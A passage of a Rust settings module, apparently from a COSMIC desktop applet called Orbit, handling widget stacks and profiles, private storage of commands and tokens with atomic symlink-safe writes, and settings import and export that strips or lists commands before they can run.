        self.desktop_stacks.iter().any(|s| s.cards.contains(&section))
    }

    pub fn is_pinned_on_resolved(&self, section: Section, target: Option<&str>, primary: Option<&str>) -> bool {
        self.desktop_stacks
            .iter()
            .any(|s| s.output.as_deref().or(primary) == target && s.cards.contains(&section))
    }

    /// Saves the current desktop stacks under a named profile (overwriting if it exists).
    #[cfg(test)]
    pub fn save_widget_profile(&mut self, name: &str) {
        let name = name.trim();
        if name.is_empty() {
            return;
        }
        let stacks = self.desktop_stacks.clone();
        match self.widget_profiles.iter_mut().find(|p| p.name.eq_ignore_ascii_case(name)) {
            Some(profile) => profile.stacks = stacks,
            None => self.widget_profiles.push(WidgetProfile { name: name.to_string(), stacks }),
        }
    }

    /// The desktop as a named profile has it, if there is one and it isn't
    /// so already (true: switched). Without the script cards deleted since
    /// the profile was saved (`scripts`: those there are); and what's kept
    /// about pinned cards follows, as when each is pinned or unpinned.
    pub fn apply_widget_profile(&mut self, name: &str, scripts: &[ScriptCard]) -> bool {
        if let Some(unified) = self
            .popup_layouts
            .iter()
            .find(|p| p.desktop_stacks.is_some() && p.name.eq_ignore_ascii_case(name.trim()))
            .cloned()
        {
            return crate::profiles::apply(self, &unified, scripts);
        }
        let Some(profile) = self.widget_profiles.iter().find(|p| p.name.eq_ignore_ascii_case(name.trim())) else {
            return false;
        };
        let mut stacks = profile.stacks.clone();
        for stack in &mut stacks {
            stack.cards.retain(|card| !matches!(card, Section::Script(id) if !scripts.iter().any(|s| s.id == *id)));
        }
        stacks.retain(|stack| !stack.cards.is_empty());
        if stacks == self.desktop_stacks {
            return false;
        }
        let pinned: Vec<Section> = stacks.iter().flat_map(|s| s.cards.iter().copied()).collect();
        self.desktop_popup_also.retain(|card| pinned.contains(card));
        self.desktop_panel_hidden.retain(|card| pinned.contains(card));
        if self.desktop_hide_panel_info {
            let new = |card: &Section| card.has_panel_info() && !self.is_pinned(*card) && !self.desktop_panel_hidden.contains(card);
            let hide: Vec<Section> = pinned.iter().copied().filter(new).collect();
            self.desktop_panel_hidden.extend(hide);
        }
        self.desktop_stacks = stacks;
        true
    }

    /// The commands the settings hold themselves, taken out of them; and
    /// with them what else Orbit acts on unasked (see `OwnCommands`).
    fn take_commands(&mut self) -> OwnCommands {
        let mut own = OwnCommands {
            backup: std::mem::take(&mut self.backup_custom_cmd),
            git_roots: std::mem::take(&mut self.git_roots),
            uptime: std::mem::take(&mut self.uptime_endpoints),
            ..OwnCommands::default()
        };
        let said = |text: Option<String>| text.filter(|text| !text.trim().is_empty());
        for scene in &mut self.scenes {
            let (command, entity) = (said(scene.command.take()), said(scene.ha_entity.take()));
            // When such a scene comes on by itself goes with what it does:
            // or who writes the shared settings picks the moment it runs.
            if command.is_some() || entity.is_some() {
                own.triggers.push((scene.id, std::mem::take(&mut scene.triggers)));
            }
            own.scenes.extend(command.map(|command| (scene.id, command)));
            own.entities.extend(entity.map(|entity| (scene.id, entity)));
        }
        own
    }

    pub fn hidden_in_popup(&self, section: Section) -> bool {
        self.is_pinned(section) && !self.desktop_popup_also.contains(&section)
    }

    pub fn hidden_on_panel(&self, section: Section) -> bool {
        self.hidden_in_popup(section) && self.desktop_panel_hidden.contains(&section)
    }

    pub fn set_desktop_hide_panel_info(&mut self, hide: bool) {
        self.desktop_hide_panel_info = hide;
        if hide {
            let pinned: Vec<Section> = self
                .desktop_stacks
                .iter()
                .flat_map(|s| s.cards.iter().copied())
                .filter(|sec| sec.has_panel_info())
                .collect();
            for sec in pinned {
                if !self.desktop_panel_hidden.contains(&sec) {
                    self.desktop_panel_hidden.push(sec);
                }
            }
        } else {
            self.desktop_panel_hidden.clear();
        }
    }

    pub fn toggle_desktop_panel_info(&mut self, section: Section) {
        if let Some(pos) = self.desktop_panel_hidden.iter().position(|c| *c == section) {
            self.desktop_panel_hidden.remove(pos);
        } else {
            self.desktop_panel_hidden.push(section);
        }
    }

    pub fn stack_layer(&self, stack: &DesktopStack) -> WidgetLayer {
        stack.layer.unwrap_or(self.desktop_layer)
    }

    pub fn next_stack_id(&self) -> u32 {
        self.desktop_stacks.iter().map(|s| s.id).max().unwrap_or(0) + 1
    }

    #[cfg(test)]
    pub fn pin_card(&mut self, section: Section, screen: (u32, u32), insets: crate::widgets::SafeInsets) {
        self.pin_card_on(section, None, None, screen, insets);
    }

    /// `primary`: the output a stack with none of its own is on.
    pub fn pin_card_on(
        &mut self,
        section: Section,
        output: Option<String>,
        primary: Option<&str>,
        screen: (u32, u32),
        insets: crate::widgets::SafeInsets,
    ) {
        let target = output.as_deref().or(primary).map(str::to_owned);
        if self.is_pinned_on_resolved(section, target.as_deref(), primary) {
            return;
        }
        if self.desktop_hide_panel_info
            && section.has_panel_info()
            && !self.desktop_panel_hidden.contains(&section)
        {
            self.desktop_panel_hidden.push(section);
        }
        if let Some(first) = self.desktop_stacks.iter_mut().find(|s| s.output.as_deref().or(primary) == target.as_deref()) {
            first.cards.push(section);
            return;
        }
        let width = 380;
        let gap = self.desktop_gap as i32;
        let (x, y) = crate::widgets::clamp_stack_pos(
            screen,
            insets,
            self.desktop_gap,
            width,
            screen.0 as i32 - insets.right - width as i32 - gap,
            insets.top + gap,
        );
        let id = self.next_stack_id();
        self.desktop_stacks.push(DesktopStack {
            id,
            x,
            y,
            width,
            cards: vec![section],
            layer: None,
            click_through: false,
            output,
        });
    }

    /// Off the desktop altogether: every stack, and what was kept about it.
    pub fn unpin_card(&mut self, section: Section) {
        for s in &mut self.desktop_stacks {
            s.cards.retain(|c| *c != section);
        }
        self.desktop_stacks.retain(|s| !s.cards.is_empty());
        self.desktop_popup_also.retain(|c| *c != section);
        self.desktop_panel_hidden.retain(|c| *c != section);
    }

    pub fn unpin_card_from_stack(&mut self, stack_id: u32, section: Section) {
        for s in &mut self.desktop_stacks {
            if s.id == stack_id {
                s.cards.retain(|c| *c != section);
            }
        }
        self.desktop_stacks.retain(|s| !s.cards.is_empty());
        if !self.is_pinned(section) {
            self.desktop_popup_also.retain(|c| *c != section);
            self.desktop_panel_hidden.retain(|c| *c != section);
        }
    }

    pub fn unpin_card_on(&mut self, section: Section, output: Option<&str>) {
        for s in &mut self.desktop_stacks {
            if s.output.as_deref() == output {
                s.cards.retain(|c| *c != section);
            }
        }
        self.desktop_stacks.retain(|s| !s.cards.is_empty());
        if !self.is_pinned(section) {
            self.desktop_popup_also.retain(|c| *c != section);
            self.desktop_panel_hidden.retain(|c| *c != section);
        }
    }

    pub fn toggle_popup_also(&mut self, section: Section) {
        if let Some(pos) = self.desktop_popup_also.iter().position(|c| *c == section) {
            self.desktop_popup_also.remove(pos);
            if self.desktop_hide_panel_info
                && section.has_panel_info()
                && !self.desktop_panel_hidden.contains(&section)
            {
                self.desktop_panel_hidden.push(section);
            }
        } else {
            self.desktop_popup_also.push(section);
        }
    }

    #[cfg(test)]
    pub fn move_card(
        &mut self,
        section: Section,
        target_stack: Option<u32>,
        index: Option<usize>,
        drop_pos: (i32, i32),
        screen: (u32, u32),
        insets: crate::widgets::SafeInsets,
    ) {
        self.move_card_from(None, section, target_stack, index, drop_pos, screen, insets);
    }

    pub fn move_card_from(
        &mut self,
        source_stack: Option<u32>,
        section: Section,
        target_stack: Option<u32>,
        index: Option<usize>,
        drop_pos: (i32, i32),
        screen: (u32, u32),
        insets: crate::widgets::SafeInsets,
    ) {
        let mut old_idx = None;
        let mut old_stack = None;
        let mut old_output = None;
        for s in &mut self.desktop_stacks {
            if source_stack.is_some_and(|src| src != s.id) {
                continue;
            }
            if let Some(pos) = s.cards.iter().position(|c| *c == section) {
                old_idx = Some(pos);
                old_stack = Some(s.id);
                old_output = s.output.clone();
                s.cards.remove(pos);
                break;
            }
        }
        match target_stack {
            Some(tid) => {
                if let Some(target) = self.desktop_stacks.iter_mut().find(|s| s.id == tid) {
                    let mut at = index.unwrap_or(target.cards.len());
                    if old_stack == Some(tid)
                        && let Some(prev) = old_idx
                        && at > prev
                    {
                        at -= 1;
                    }
                    let at = at.min(target.cards.len());
                    target.cards.insert(at, section);
                }
            }
            None => {
                let width = 380;
                let (x, y) = crate::widgets::clamp_stack_pos(
                    screen,
                    insets,
                    self.desktop_gap,
                    width,
                    drop_pos.0,
                    drop_pos.1,
                );
                let id = self.next_stack_id();
                self.desktop_stacks.push(DesktopStack {
                    id,
                    x,
                    y,
                    width,
                    cards: vec![section],
                    layer: None,
                    click_through: false,
                    output: old_output,
                });
            }
        }
        self.desktop_stacks.retain(|s| !s.cards.is_empty());
    }

    /// The gap changed: every stack kept inside its screen's safe area by the
    /// new one. `geometry`: each stack's id, screen and panel insets.
    pub fn set_gap(&mut self, gap: i32, geometry: &[(u32, (u32, u32), crate::widgets::SafeInsets)]) {
        self.desktop_gap = gap.clamp(4, 32) as u16;
        let gap = self.desktop_gap;
        for s in &mut self.desktop_stacks {
            if let Some(&(_, screen, insets)) = geometry.iter().find(|(id, ..)| *id == s.id) {
                (s.x, s.y) = crate::widgets::clamp_stack_pos(screen, insets, gap, s.width, s.x, s.y);
            }
        }
    }

    pub fn move_stack(&mut self, id: u32, x: i32, y: i32, screen: (u32, u32), insets: crate::widgets::SafeInsets) {
        let gap = self.desktop_gap;
        if let Some(s) = self.desktop_stacks.iter_mut().find(|s| s.id == id) {
            let (nx, ny) = crate::widgets::clamp_stack_pos(screen, insets, gap, s.width, x, y);
            s.x = nx;
            s.y = ny;
        }
    }

    pub fn resize_stack(&mut self, id: u32, width: u32, screen: (u32, u32), insets: crate::widgets::SafeInsets) {
        let gap = self.desktop_gap;
        if let Some(s) = self.desktop_stacks.iter_mut().find(|s| s.id == id) {
            s.width = width.clamp(260, 720);
            let (nx, ny) = crate::widgets::clamp_stack_pos(screen, insets, gap, s.width, s.x, s.y);
            s.x = nx;
            s.y = ny;
        }
    }

    pub fn set_stack_output(
        &mut self,
        id: u32,
        output: Option<String>,
        screen: (u32, u32),
        insets: crate::widgets::SafeInsets,
    ) {
        let gap = self.desktop_gap;
        if let Some(s) = self.desktop_stacks.iter_mut().find(|s| s.id == id) {
            s.output = output;
            let (nx, ny) = crate::widgets::clamp_stack_pos(screen, insets, gap, s.width, s.x, s.y);
            s.x = nx;
            s.y = ny;
        }
    }

    pub fn save(&self) {
        // A preview's settings are for that run only.
        if previewing() {
            return;
        }
        let Some(c) = config() else { return };
        // Without the commands: COSMIC's config folder is shared with other
        // Flatpaks (see `custom`), so none is read from there either.
        let mut shared = self.clone();
        shared.take_commands();
        if let Err(err) = c.set("prefs", &shared) {
            tracing::warn!("cannot save settings: {err}");
        }
    }

    /// Saves `Prefs` on a background thread with latest-wins ordering so card
    /// fold/open animations and UI interactions never block on disk I/O.
    pub fn save_later(&self) {
        if previewing() {
            return;
        }
        use std::sync::{LazyLock, Mutex, atomic::{AtomicU64, Ordering}};
        static SERIAL: AtomicU64 = AtomicU64::new(0);
        static LOCK: LazyLock<Mutex<()>> = LazyLock::new(|| Mutex::new(()));
        let seq = SERIAL.fetch_add(1, Ordering::Relaxed) + 1;
        let mut shared = self.clone();
        shared.take_commands();
        std::thread::spawn(move || {
            let _guard = LOCK.lock().unwrap_or_else(|e| e.into_inner());
            if SERIAL.load(Ordering::Relaxed) > seq {
                return;
            }
            if let Some(c) = config()
                && let Err(err) = c.set("prefs", &shared)
            {
                tracing::warn!("cannot save settings: {err}");
            }
        });
    }
}

/// The commands the settings hold themselves (a scene's, the backups
/// card's), as kept privately in `commands.json`: scenes by their id. And
/// what else Orbit acts on by itself, which another app writing COSMIC's
/// config could aim: the folders `git` is run in (a repository's own
/// config names programs for it to run), the addresses the uptime card
/// asks, and the Home Assistant entity a scene turns on with the token.
#[derive(serde::Serialize, serde::Deserialize)]
#[serde(default)]
struct OwnCommands {
    backup: String,
    scenes: Vec<(u32, String)>,
    entities: Vec<(u32, String)>,
    /// The triggers of the scenes that have a command or an entity.
    triggers: Vec<(u32, Vec<Trigger>)>,
    git_roots: Vec<String>,
    uptime: Vec<crate::uptime::Endpoint>,
}

impl Default for OwnCommands {
    fn default() -> Self {
        Self { backup: String::new(), scenes: Vec::new(), entities: Vec::new(), triggers: Vec::new(), git_roots: vec![GIT_ROOT.into()], uptime: Vec::new() }
    }
}

/// Where the Git card looks until told otherwise.
const GIT_ROOT: &str = "~/Projects";

/// The private commands put into settings read from the shared ones.
pub fn load_commands(prefs: &mut Prefs) {
    let own: OwnCommands = load_json(private("commands.json"), "commands");
    fn of<T: Clone>(list: &[(u32, T)], scene: u32) -> Option<T> {
        list.iter().find(|(id, _)| *id == scene).map(|(_, kept)| kept.clone())
    }
    for scene in &mut prefs.scenes {
        scene.command = of(&own.scenes, scene.id);
        scene.ha_entity = of(&own.entities, scene.id);
        if scene.command.is_some() || scene.ha_entity.is_some() {
            scene.triggers = of(&own.triggers, scene.id).unwrap_or_default();
        }
    }
    prefs.backup_custom_cmd = own.backup;
    prefs.git_roots = own.git_roots;
    prefs.uptime_endpoints = own.uptime;
}

/// The settings' commands kept privately: all of them, so a scene that's
/// gone leaves none behind for the next one made with its id. Before the
/// settings themselves are saved, as the tiles are (`Settings::change_custom`).
pub fn save_commands(prefs: &Prefs) {
    let own = prefs.clone().take_commands();
    if let Some(path) = private("commands.json") {
        if let Err(err) = write_private(&path, &serde_json::to_vec_pretty(&own).unwrap_or_default()) {
            tracing::warn!("cannot save your commands: {err}");
        }
    }
}

/// All that Orbit keeps privately (but the SSH places), put into settings
/// read from the shared ones: what runs, and what holds a secret.
pub fn load_private(prefs: &mut Prefs) {
    prefs.custom = load_custom();
    prefs.scripts = load_scripts();
    load_own(prefs);
}

/// The private parts that are the settings' own fields (the tiles and the
/// script cards are lists of their own): the settings window's too.
pub fn load_own(prefs: &mut Prefs) {
    prefs.ha_url = load_text(HA_URL);
    prefs.ha_token = load_text(HA_TOKEN);
    load_commands(prefs);
}

/// Where the user's own tiles are kept: Orbit's own config folder, which in
/// the Flatpak is private to it (~/.var/app/<id>/config), unlike COSMIC's.
fn custom_path() -> Option<std::path::PathBuf> {
    private("custom-tiles.json")
}

/// A file in Orbit's own config folder (private to it in the Flatpak).
pub(crate) fn private(name: &str) -> Option<std::path::PathBuf> {
    Some(config_home()?.join(crate::APP_ID).join(name))
}

fn config_home() -> Option<std::path::PathBuf> {
    // A test's files are in a folder of its own, never the user's.
    if cfg!(test) {
        return Some(std::env::temp_dir().join(format!("orbit-test-{}", std::process::id())));
    }
    std::env::var_os("XDG_CONFIG_HOME")
        .map(std::path::PathBuf::from)
        .or_else(|| std::env::var_os("HOME").map(|home| std::path::Path::new(&home).join(".config")))
}

/// The SSH places used lately, saved privately.
pub fn save_recent_ssh(recent: &[String]) {
    if let Some(path) = private("recent-ssh.json") {
        write_private_later(path, serde_json::to_vec(recent).unwrap_or_default());
    }
}

/// Home Assistant's address and token, each a private file.
pub const HA_URL: &str = "ha-url";
pub const HA_TOKEN: &str = "ha-token";

/// Whether a private file was written since it was last asked about
/// (`seen`: its time then, now set to this one's): another process's save,
/// noticed without reading the file each second.
pub fn newer(name: &str, seen: &mut Option<std::time::SystemTime>) -> bool {
    let now = private(name).and_then(|path| std::fs::metadata(path).ok()?.modified().ok());
    std::mem::replace(seen, now) != now
}

/// A private file's text, trimmed; empty without one.
pub fn load_text(name: &str) -> String {
    private(name).and_then(|path| std::fs::read_to_string(path).ok()).map(|text| text.trim().to_string()).unwrap_or_default()
}

pub fn save_text(name: &str, text: &str) {
    if let Some(path) = private(name) {
        if let Err(err) = write_private(&path, text.trim().as_bytes()) {
            tracing::warn!("cannot save {name}: {err}");
        }
    }
}

/// The SSH places as 1.0.0 kept them, in the shared settings.
fn old_recent_ssh() -> Vec<String> {
    #[derive(serde::Deserialize, Default)]
    #[serde(default, rename = "Prefs")]
    struct Old {
        recent_ssh: Vec<String>,
    }
    config().and_then(|c| c.get::<Old>("prefs").ok()).map(|old| old.recent_ssh).unwrap_or_default()
}

/// Minutes focused with the pomodoro by day, kept privately.
pub fn load_focus() -> crate::pomodoro::Days {
    private("focus.json").and_then(|path| std::fs::read(path).ok()).and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default()
}

pub fn save_focus(days: &crate::pomodoro::Days) {
    if let Some(path) = private("focus.json") {
        write_private_later(path, serde_json::to_vec(days).unwrap_or_default());
    }
}

/// The alarms, kept privately.
pub fn load_alarms() -> Vec<crate::alarms::Alarm> {
    private("alarms.json").and_then(|path| std::fs::read(path).ok()).and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default()
}

pub fn save_alarms(alarms: &[crate::alarms::Alarm]) {
    if let Some(path) = private("alarms.json") {
        write_private_later(path, serde_json::to_vec(alarms).unwrap_or_default());
    }
}

/// The note card's text, kept privately.
pub fn load_note() -> String {
    private("note.txt").and_then(|path| std::fs::read_to_string(path).ok()).unwrap_or_default()
}

/// Saves run on threads of their own: one at a time, and one started
/// after (`at`) is never written over by an older one.
pub fn save_note(text: &str, at: std::time::Instant) {
    static WRITTEN: std::sync::Mutex<Option<std::time::Instant>> = std::sync::Mutex::new(None);
    let mut written = WRITTEN.lock().unwrap_or_else(|e| e.into_inner());
    if written.is_some_and(|w| w >= at) {
        return;
    }
    *written = Some(at);
    if let Some(path) = private("note.txt") {
        if let Err(err) = write_private(&path, text.as_bytes()) {
            tracing::warn!("cannot save the note: {err}");
        }
    }
}

/// Written whole and then moved into place, readable by the user alone.
/// Not in a preview: its changes are for that run only.
pub(crate) fn write_private(path: &std::path::Path, bytes: &[u8]) -> std::io::Result<()> {
    if previewing() {
        return Ok(());
    }
    write_atomic(path, bytes, true)
}

/// Schedules a private write on a background worker thread, preserving per-path
/// ordering so the UI thread never blocks on disk I/O or `fsync`.
pub(crate) fn write_private_later(path: std::path::PathBuf, bytes: Vec<u8>) {
    if previewing() {
        return;
    }
    use std::{
        collections::HashMap,
        path::PathBuf,
        sync::{Arc, LazyLock, Mutex},
    };
    type WriteLockMap = HashMap<PathBuf, (u64, Arc<Mutex<()>>)>;
    static SERIAL: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    static LOCKS: LazyLock<Mutex<WriteLockMap>> = LazyLock::new(|| Mutex::new(HashMap::new()));
    let seq = SERIAL.fetch_add(1, std::sync::atomic::Ordering::Relaxed) + 1;
    let file_lock = {
        let mut map = LOCKS.lock().unwrap_or_else(|e| e.into_inner());
        let entry = map.entry(path.clone()).or_insert_with(|| (0, std::sync::Arc::new(Mutex::new(()))));
        entry.0 = seq;
        entry.1.clone()
    };
    std::thread::spawn(move || {
        let _guard = file_lock.lock().unwrap_or_else(|e| e.into_inner());
        let current = LOCKS.lock().unwrap_or_else(|e| e.into_inner()).get(&path).map(|(s, _)| *s).unwrap_or(seq);
        if current > seq {
            return;
        }
        if let Err(err) = write_atomic(&path, &bytes, true) {
            tracing::warn!("cannot save {}: {err}", path.display());
        }
    });
}

/// Atomically writes `bytes` to `path` via a random-named temp file opened with
/// `O_CREAT | O_EXCL` so a pre-planted symlink in the same directory can never
/// be followed. When `private` is true, parent directories are created `0o700`
/// and the file is created `0o600`.
pub(crate) fn write_atomic(path: &std::path::Path, bytes: &[u8], private: bool) -> std::io::Result<()> {
    use std::{
        io::Write,
        os::unix::fs::{DirBuilderExt, OpenOptionsExt},
    };
    let dir = path.parent().ok_or(std::io::ErrorKind::NotFound)?;
    if private {
        std::fs::DirBuilder::new().recursive(true).mode(0o700).create(dir)?;
    } else {
        std::fs::create_dir_all(dir)?;
    }
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("orbit");
    let pid = std::process::id();
    let mut part = None;
    let mut file = None;
    for _ in 0..8 {
        let suffix = crate::host::hex_random::<8>().unwrap_or_else(|| format!("{:x}", std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_nanos())));
        let candidate = dir.join(format!(".{name}.{pid}.{suffix}.part"));
        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create_new(true);
        if private {
            opts.mode(0o600);
        }
        match opts.open(&candidate) {
            Ok(f) => {
                part = Some(candidate);
                file = Some(f);
                break;
            }
            Err(err) if err.kind() == std::io::ErrorKind::AlreadyExists => continue,
            Err(err) => return Err(err),
        }
    }
    let (Some(part), Some(mut file)) = (part, file) else {
        return Err(std::io::Error::new(std::io::ErrorKind::AlreadyExists, "could not create unique temp file"));
    };
    let res = (|| {
        file.write_all(bytes)?;
        file.sync_all()?;
        drop(file);
        std::fs::rename(&part, path)
    })();
    if res.is_err() {
        _ = std::fs::remove_file(&part);
    }
    res
}

/// Reads a regular (non-symlink) file up to `max_bytes`, returning `InvalidData`
/// if it is a symlink, non-regular file, or exceeds the limit.
pub(crate) fn read_regular_bounded(path: &std::path::Path, max_bytes: u64) -> std::io::Result<Vec<u8>> {
    use std::{io::Read, os::unix::fs::OpenOptionsExt};
    let meta = std::fs::symlink_metadata(path)?;
    if meta.file_type().is_symlink() || !meta.is_file() {
        return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, "not a regular file"));
    }
    let file = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
        .open(path)?;
    let fmeta = file.metadata()?;
    if !fmeta.is_file() || fmeta.len() > max_bytes {
        return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, "file too large or not regular"));
    }
    let mut buf = Vec::with_capacity(fmeta.len().min(max_bytes) as usize);
    file.take(max_bytes + 1).read_to_end(&mut buf)?;
    if buf.len() as u64 > max_bytes {
        return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, "file exceeds size limit"));
    }
    Ok(buf)
}

pub(crate) fn read_regular_string(path: &std::path::Path, max_bytes: u64) -> std::io::Result<String> {
    let bytes = read_regular_bounded(path, max_bytes)?;
    String::from_utf8(bytes).map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))
}

/// The user's tiles. A file that doesn't read (a hand edit gone wrong) is
/// moved aside, not later overwritten with nothing.
pub fn load_custom() -> Vec<Custom> {
    load_list(custom_path(), "tiles")
}

/// Written whole and then moved into place, readable by the user alone.
pub fn save_custom(custom: &[Custom]) {
    save_list(custom_path(), custom, "tiles");
}

/// The user's script cards, kept as their tiles are.
pub fn load_scripts() -> Vec<ScriptCard> {
    load_list(private("script-cards.json"), "script cards")
}

pub fn save_scripts(scripts: &[ScriptCard]) {
    save_list(private("script-cards.json"), scripts, "script cards");
}

pub(crate) fn load_list<T: serde::de::DeserializeOwned>(path: Option<std::path::PathBuf>, what: &str) -> Vec<T> {
    load_json(path, what)
}

/// A private file read; one that doesn't read is kept aside, not written
/// over by the next save.
fn load_json<T: serde::de::DeserializeOwned + Default>(path: Option<std::path::PathBuf>, what: &str) -> T {
    let Some(path) = path else { return T::default() };
    let Ok(bytes) = std::fs::read(&path) else { return T::default() };
    serde_json::from_slice(&bytes).unwrap_or_else(|err| {
        let aside = path.with_extension("json.bad");
        tracing::warn!("your {what} in {} don't read ({err}); kept as {}", path.display(), aside.display());
        _ = std::fs::rename(&path, aside);
        T::default()
    })
}

pub(crate) fn save_list<T: serde::Serialize>(path: Option<std::path::PathBuf>, list: &[T], what: &str) {
    let Some(path) = path else { return };
    if let Err(err) = write_private(&path, &serde_json::to_vec_pretty(list).unwrap_or_default()) {
        tracing::warn!("cannot save your {what}: {err}");
    }
}

/// All the settings as one file (JSON), to keep or take to another
/// computer: the shared ones (with the scenes' and the backups' commands,
/// where `prefs` has them: see `load_commands`), and the user's own tiles
/// and script cards with their commands. Not the SSH places used lately,
/// nor Home Assistant's address and token, nor anything kept elsewhere
/// (passwords are the keyring's).
pub fn export(prefs: &Prefs, tiles: &[Custom], scripts: &[ScriptCard]) -> String {
    let file = serde_json::json!({ "orbit": env!("CARGO_PKG_VERSION"), "prefs": prefs, "tiles": tiles, "scripts": scripts });
    serde_json::to_string_pretty(&file).unwrap_or_default()
}

/// What `export` wrote, read back: all of it, or what's wrong with it.
/// Every part has to be there: any other JSON isn't Orbit's settings.
pub fn import(text: &str) -> Result<(Prefs, Vec<Custom>, Vec<ScriptCard>), String> {
    #[derive(serde::Deserialize)]
    struct File {
        #[serde(rename = "orbit")]
        _orbit: String,
        prefs: Prefs,
        tiles: Vec<Custom>,
        scripts: Vec<ScriptCard>,
    }
    let file: File = serde_json::from_str(text).map_err(|err| err.to_string())?;
    Ok((file.prefs, file.tiles, file.scripts))
}

/// Everything in a settings file that Orbit would run on this computer,
/// each with the name of what runs it: the tiles' commands and status
/// commands, the script cards' commands (those run by themselves while
/// the popup is open), the scenes' (run by their triggers too) and the
/// backups card's. A file from someone else is code: these are shown
/// before any of it is imported.
pub fn commands(prefs: &Prefs, tiles: &[Custom], scripts: &[ScriptCard]) -> Vec<(String, String)> {
    let tiles = tiles.iter().flat_map(|t| [(t.name.as_str(), t.command.as_str()), (t.name.as_str(), t.status.as_str())]);
    let scripts = scripts.iter().map(|s| (s.name.as_str(), s.command.as_str()));
    // A scene's command, and the Home Assistant entity it turns on.
    let scenes = prefs.scenes.iter().flat_map(|s| [&s.command, &s.ha_entity].map(|did| (s.name.as_str(), did.as_deref().unwrap_or_default())));
    let backup = [(crate::i18n::T.section_backups, prefs.backup_custom_cmd.as_str())];
    // Where git is run and what the uptime card asks: not commands, but a
    // file's to aim (see `OwnCommands`). Not the folder every Orbit starts with.
    let roots = prefs.git_roots.iter().filter(|root| *root != GIT_ROOT).map(|root| (crate::i18n::T.section_git, root.as_str()));
    let asked = prefs.uptime_endpoints.iter().map(|e| (crate::i18n::T.section_uptime, e.target.as_str()));
    (tiles.chain(scripts).chain(scenes).chain(backup).chain(roots).chain(asked))
        .filter(|(_, command)| !command.trim().is_empty())
        .map(|(name, command)| (name.to_string(), command.to_string()))
        .collect()
}

/// Imported settings without the places of the file's own tiles and
/// script cards (which stay behind, with their commands), and without its
/// scenes' and backups' commands: the user's own now keep theirs, after
/// the rest (`now`: with its commands, see `load_commands`).
pub fn without_commands(mut prefs: Prefs, now: &Prefs) -> Prefs {
    let custom = |tile: &Tile| matches!(tile, Tile::Custom(_));
    let script = |section: &Section| matches!(section, Section::Script(_));
    prefs.tiles.retain(|t| !custom(t));
    prefs.tiles.extend(now.tiles.iter().copied().filter(custom));
    prefs.small.retain(|t| !custom(t));
    prefs.small.extend(now.small.iter().copied().filter(custom));
    prefs.sections.retain(|s| !script(s));
    prefs.sections.extend(now.sections.iter().copied().filter(script));
    prefs.placement.retain(|(s, _)| !script(s));
    prefs.placement.extend(now.placement.iter().copied().filter(|(s, _)| script(s)));
    // Nor are the user's script cards the file's to put on the desktop or inside saved layouts, where they'd run.
    for stack in prefs.desktop_stacks.iter_mut().chain(prefs.widget_profiles.iter_mut().flat_map(|profile| &mut profile.stacks)) {
        stack.cards.retain(|card| !script(card));
    }
    crate::profiles::scrub_scripts(&mut prefs.popup_layouts);
    prefs.desktop_stacks.retain(|stack| !stack.cards.is_empty());
    prefs.desktop_popup_also.retain(|card| !script(card));
    // The scenes are the file's: none of them runs anything here.
    prefs.take_commands();
    prefs.backup_custom_cmd = now.backup_custom_cmd.clone();
    prefs.git_roots = now.git_roots.clone();
    prefs.uptime_endpoints = now.uptime_endpoints.clone();
    prefs
}

/// Imported settings put in place of the ones now, saved as the app saves
/// them; with the file's tiles and script cards (`own`), or without: then
/// the user's stay as they are. The settings of before are kept first, in
/// Orbit's own folder, as a file to import back; if that can't be
/// written, nothing changes.
pub fn replace(prefs: Prefs, own: Option<(&[Custom], &[ScriptCard])>) -> Result<(), String> {
    let mut now = Prefs::load_shared();
    load_commands(&mut now);
    let aside = private("before-import.json").ok_or("no config folder")?;
    write_private(&aside, export(&now, &load_custom(), &load_scripts()).as_bytes()).map_err(|err| format!("{}: {err}", aside.display()))?;
    let mut prefs = match own {
        // The user's own first: the applet looks for them when the shared ones change.
        Some((tiles, scripts)) => {
            save_custom(tiles);
            save_scripts(scripts);
            prefs
        }
        None => without_commands(prefs, &now),
    };
    // Which Orbit ran here last is this computer's to know.
    prefs.seen_version = now.seen_version;
    // The commands first, as the tiles above.
    save_commands(&prefs);
    prefs.save();
    Ok(())
}

/// A COSMIC on/off setting, read and written as COSMIC Settings does.
pub struct Flag(pub &'static str, pub &'static str);

pub const DND: Flag = Flag("com.system76.CosmicNotifications", "do_not_disturb");
pub const DARK: Flag = Flag("com.system76.CosmicTheme.Mode", "is_dark");

impl Flag {
    pub fn get(&self) -> bool {
        Config::new(self.0, 1).and_then(|c| c.get(self.1)).unwrap_or(false)
    }

    pub fn set(&self, on: bool) {
        if let Err(err) = Config::new(self.0, 1).and_then(|c| c.set(self.1, on)) {
            tracing::warn!("cannot set {}: {err}", self.1);
        }
    }
}

/// Where COSMIC keeps its clock's settings (its time applet's).
const CLOCK: &str = "com.system76.CosmicAppletTime";

/// COSMIC's own clock, as Settings > Time & Language > Date & Time sets
/// it: 24-hour time, and the week's first day (0 Monday … 6 Sunday). None
/// for what was never set there.
pub fn cosmic_clock() -> (Option<bool>, Option<u8>) {
    let Ok(c) = Config::new(CLOCK, 1) else { return (None, None) };
    (c.get("military_time").ok(), c.get::<u8>("first_day_of_week").ok().filter(|day| *day <= 6))
}

/// Fires when the COSMIC settings the tiles show change elsewhere
/// (cosmic-comp's: the keyboard layouts), or its clock's.
pub fn changes() -> cosmic::iced::Subscription<()> {
    cosmic::iced::Subscription::run(|| watch(&[DND.0, DARK.0, "com.system76.CosmicComp", CLOCK]))
}

/// Fires when Orbit's settings are saved: by the settings window, or the applet.
pub fn prefs_changes() -> cosmic::iced::Subscription<()> {
    cosmic::iced::Subscription::run(|| watch(&[crate::APP_ID]))
}

fn watch(names: &'static [&'static str]) -> impl futures::Stream<Item = ()> {
    cosmic::iced::stream::channel(4, async |out| {
        let watchers: Vec<_> = names
            .iter()
            .copied()
            .filter_map(|name| {
